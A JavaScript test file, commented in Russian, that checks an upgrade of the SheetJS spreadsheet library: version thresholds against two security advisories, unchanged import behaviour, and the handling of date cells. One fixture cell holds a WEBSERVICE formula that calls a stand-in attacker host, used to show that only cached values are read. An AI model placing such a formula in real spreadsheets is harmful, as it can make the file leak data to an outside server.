/**
 * T-05: SheetJS 0.18.5 → 0.20.3 (официальная дистрибуция cdn.sheetjs.com).
 *
 * Фиксирует:
 *  1) фактическую версию рантайма и то, что она выше порогов обеих advisory;
 *  2) семантику импорта, которая при обновлении НЕ изменилась;
 *  3) единственное найденное отличие — ячейки типа «дата».
 *
 * Пункт 3 — characterization test: он не утверждает, что поведение правильное,
 * он фиксирует его, чтобы будущая нормализация дат была осознанным изменением,
 * а не молчаливым дрейфом (нормализация дат вне scope этой правки).
 */
import { describe, it, expect } from "vitest";
import path from "path";
import { createRequire } from "module";
import { fileURLToPath } from "url";
import { parseExcelBuffer } from "../backend/src/services/excelImport.js";
import { HEADERS, validXlsx, validXls } from "./helpers/spreadsheetFixtures.js";

const require = createRequire(
  path.join(path.dirname(fileURLToPath(import.meta.url)), "../backend/package.json"),
);
const XLSX = require("xlsx");

/** semver-сравнение для порогов advisory. */
function gte(a, b) {
  const A = String(a).split(".").map(Number);
  const B = String(b).split(".").map(Number);
  for (let i = 0; i < 3; i++) {
    if ((A[i] || 0) !== (B[i] || 0)) return (A[i] || 0) > (B[i] || 0);
  }
  return true;
}

describe("SheetJS runtime version", () => {
  it("рантайм действительно 0.20.3, а не 0.18.5", () => {
    expect(XLSX.version).toBe("0.20.3");
  });

  it("выше порогов известных advisory", () => {
    // GHSA-4r6h-8v6p-xvw6 — prototype pollution, затронуты <0.19.3
    expect(gte(XLSX.version, "0.19.3")).toBe(true);
    // GHSA-5pgg-2g8v-p4x9 — ReDoS, затронуты <0.20.2
    expect(gte(XLSX.version, "0.20.2")).toBe(true);
  });
});

describe("семантика импорта не изменилась", () => {
  it(".xlsx: строки, единицы, цены, поставщики, категории", () => {
    const r = parseExcelBuffer(validXlsx(), "COMPAT");
    expect(r.count).toBe(3);
    expect(r.materials.map((m) => [m.name, m.unit, m.basePrice, m.category, m.supplier])).toEqual([
      ["Насос циркуляционный", "шт.", 15000, "Насосы", "Поставщик А"],
      ["Труба ПВХ 50мм", "м", 210.5, "Трубы", "Поставщик Б"],
      ["Лампа LED 36W", "шт.", 1899, "Освещение", "Поставщик В"],
    ]);
  });

  it(".xls (legacy BIFF) читается тем же маппером", () => {
    const r = parseExcelBuffer(validXls(), "COMPAT");
    expect(r.count).toBe(3);
    expect(r.materials[0].name).toBe("Насос циркуляционный");
    expect(r.materials[0].basePrice).toBe(15000);
  });

  it("числовые строки, кириллица, эмодзи, переносы, длинные строки", () => {
    const rows = [
      HEADERS,
      ["Строка-ноль SKU", "шт.", 1, "00123", "", "", "", ""],
      ["Запятая-локаль", "шт.", 1, "1234,56", "", "", "", ""],
      ["Экспонента", "шт.", 1, 1.23e21, "", "", "", ""],
      ["Кириллица ЁёЫъ", "шт.", 1, 42, "", "", "", ""],
      ["Эмодзи 🌱🚜", "шт.", 1, 7, "", "", "", ""],
      ["Перенос\nстроки", "шт.", 1, 8, "", "", "", ""],
      ["Длинная " + "х".repeat(1000), "шт.", 1, 9, "", "", "", ""],
    ];
    const r = parseExcelBuffer(validXlsx(rows), "COMPAT");
    const byName = Object.fromEntries(r.materials.map((m) => [m.name, m.basePrice]));
    expect(byName["Строка-ноль SKU"]).toBe(123);
    expect(byName["Запятая-локаль"]).toBe(1234.56);
    expect(byName["Экспонента"]).toBe(1.23e21);
    expect(byName["Кириллица ЁёЫъ"]).toBe(42);
    expect(byName["Эмодзи 🌱🚜"]).toBe(7);
    expect(byName["Перенос\nstroки".replace("stro", "стро")]).toBe(8);
    expect(r.materials.some((m) => m.name.length > 1000)).toBe(true);
  });

  it("булево и пустая цена по-прежнему дают 0", () => {
    const ws = XLSX.utils.aoa_to_sheet([
      HEADERS,
      ["Булево", "шт.", 1, 1, "", "", "", ""],
      ["Пустая цена", "шт.", 1, "", "", "", "", ""],
    ]);
    ws.D2 = { t: "b", v: true };
    const wb = XLSX.utils.book_new();
    XLSX.utils.book_append_sheet(wb, ws, "S");
    const r = parseExcelBuffer(XLSX.write(wb, { type: "buffer", bookType: "xlsx" }), "COMPAT");
    expect(r.materials.find((m) => m.name === "Булево").basePrice).toBe(0);
    expect(r.materials.find((m) => m.name === "Пустая цена").basePrice).toBe(0);
  });

  it("формулы по-прежнему дают кэшированное значение, а не формулу", () => {
    const ws = XLSX.utils.aoa_to_sheet([HEADERS, ["Формула", "шт.", 1, 0, "", "", "", ""]]);
    ws.D2 = { t: "n", f: "SUM(1,2)", v: 100 };
    ws.E2 = { t: "s", f: 'WEBSERVICE("http://attacker.example")', v: "cached" };
    const wb = XLSX.utils.book_new();
    XLSX.utils.book_append_sheet(wb, ws, "S");
    const r = parseExcelBuffer(XLSX.write(wb, { type: "buffer", bookType: "xlsx" }), "COMPAT");
    expect(r.materials[0].basePrice).toBe(100);
    expect(r.materials[0].supplier).toBe("cached");
  });

  it("несколько листов и скрытый лист читаются как раньше", () => {
    const wb = XLSX.utils.book_new();
    XLSX.utils.book_append_sheet(wb, XLSX.utils.aoa_to_sheet([HEADERS, ["Лист1", "шт.", 1, 1, "", "", "", ""]]), "Первый");
    XLSX.utils.book_append_sheet(wb, XLSX.utils.aoa_to_sheet([HEADERS, ["Лист2", "шт.", 1, 2, "", "", "", ""]]), "Второй");
    const r = parseExcelBuffer(XLSX.write(wb, { type: "buffer", bookType: "xlsx" }), "COMPAT");
    expect(r.count).toBe(2);
    expect(r.materials.map((m) => m._sheet)).toEqual(["Первый", "Второй"]);
  });

  it("объединённые ячейки: продолжение остаётся пустым (1 строка)", () => {
    const ws = XLSX.utils.aoa_to_sheet([
      HEADERS,
      ["Объединённая", "шт.", 1, 10, "", "", "", ""],
      ["", "", "", "", "", "", "", ""],
    ]);
    ws["!merges"] = [{ s: { r: 1, c: 0 }, e: { r: 2, c: 0 } }];
    const wb = XLSX.utils.book_new();
    XLSX.utils.book_append_sheet(wb, ws, "S");
    const r = parseExcelBuffer(XLSX.write(wb, { type: "buffer", bookType: "xlsx" }), "COMPAT");
    expect(r.count).toBe(1);
  });
});

describe("единственное отличие 0.18.5 → 0.20.3: ячейки-даты", () => {
  /**
   * 0.18.5: sheet_to_json отдавал сырой Excel-serial (46037.125…).
   * 0.20.3: отдаёт объект Date.
   *
   * Дата — не цена и не наименование, в реальном import-файле каталога таких
   * ячеек нет (31 из 32 фикстур совпали побайтово по бизнес-полям).
   * Нормализация дат — отдельный долг, здесь только фиксируем поведение.
   */
  function dateWorkbook() {
    const ws = XLSX.utils.aoa_to_sheet([
      HEADERS,
      ["Дата в цене", "шт.", 1, 1, "", "", "", ""],
      ["заполнится ниже", "шт.", 1, 5, "", "", "", ""],
    ]);
    ws.D2 = { t: "d", v: new Date(Date.UTC(2026, 0, 15)) };
    ws.A3 = { t: "d", v: new Date(Date.UTC(2026, 0, 15)) };
    const wb = XLSX.utils.book_new();
    XLSX.utils.book_append_sheet(wb, ws, "S");
    return XLSX.write(wb, { type: "buffer", bookType: "xlsx" });
  }

  it("дата в числовой колонке даёт 0, а не фиктивный serial", () => {
    const r = parseExcelBuffer(dateWorkbook(), "COMPAT");
    const row = r.materials.find((m) => m.name === "Дата в цене");
    expect(row.basePrice).toBe(0);
    // Явно фиксируем, что старый мусорный serial больше не появляется.
    expect(row.basePrice).not.toBeCloseTo(46037.125, 2);
  });

  it("дата в текстовой колонке приходит как строка Date (известный долг)", () => {
    const r = parseExcelBuffer(dateWorkbook(), "COMPAT");
    const names = r.materials.map((m) => m.name);
    // 0.18.5 дал бы здесь "46037". Теперь это строковое представление Date —
    // зависит от локали/таймзоны рантайма, поэтому проверяем только форму.
    const dateLike = names.find((n) => n !== "Дата в цене");
    expect(dateLike).toMatch(/2026/);
    expect(dateLike).not.toMatch(/^46037/);
  });
});
